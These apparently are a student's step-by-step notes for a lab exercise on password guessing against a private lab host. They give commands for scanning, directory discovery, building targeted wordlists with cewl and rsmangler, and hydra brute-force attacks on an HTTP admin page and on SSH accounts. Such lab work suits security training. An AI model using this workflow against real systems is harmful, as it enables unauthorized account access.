# Password guessing step by step

---

## Deliverable 1 – NSLookup 

```
nslookup 10.0.5.21 10.0.5.22
nslookup 10.0.5.21
```

## Deliverable 2 -sS -sV -Pn(not needed and does slow down the process)

```
nmap -sS -sV -Pn 10.0.5.21
```
## Deliverable 3 – Hidden Directories

```
dirb http://10.0.5.21/ -r
```
## Deliverable 4

```
http://10.0.5.21/admin/
```
## CEWL

```
cewl -d 1 --with-numbers -m 5 -w frodo.txt http://10.0.5.21/bios/frodo
cewl -d 1 --with-numbers -m 5 -w bilbo.txt http://10.0.5.21/bios/bilbo
cewl -d 1 --with-numbers -m 5 -w pippin.txt http://10.0.5.21/bios/pippin
cewl -d 1 --with-numbers -m 5 -w samwise.txt http://10.0.5.21/bios/samwise
```
## added words into 

```
nano frodo_source.txt
nano bilbo_source.txt
nano pippin_source.txt
nano samwise_source.txt
```

## rsmangler
```
rsmangler -f frodo_source.txt -m 9 -x 12 > frodo_mangled.txt
rsmangler -f bilbo_source.txt -m 9 -x 12 > bilbo_mangled.txt
rsmangler -f pippin_source.txt -m 9 -x 12 > pippin_mangled.txt
rsmangler -f samwise_source.txt -m 9 -x 12 > samwise_mangled.txt

wc -l *_mangled.txt
```
## Deliverable 5 – HTTP Password Guessing

```
hydra -l frodo -P frodo_mangled.txt 10.0.5.21 http-get /admin/
hydra -l bilbo -P bilbo_mangled.txt 10.0.5.21 http-get /admin/
hydra -l pippin -P pippin_mangled.txt 10.0.5.21 http-get /admin/
hydra -l samwise -P samwise_mangled.txt 10.0.5.21 http-get /admin/
```
## Deliverable 6 – SSH Password Guessing

```
hydra -l frodo.baggins -P frodo_mangled.txt 10.0.5.21 ssh
hydra -l bilbo.baggins -P bilbo_mangled.txt 10.0.5.21 ssh
hydra -l samwise.gamgee -P samwise_mangled.txt 10.0.5.21 ssh
hydra -l peregrin.took -P pippin_mangled.txt 10.0.5.21 ssh
```

## Testing 

```
ssh frodo.baggins@10.0.5.21
ssh bilbo.baggins@10.0.5.21
ssh samwise.gamgee@10.0.5.21
```
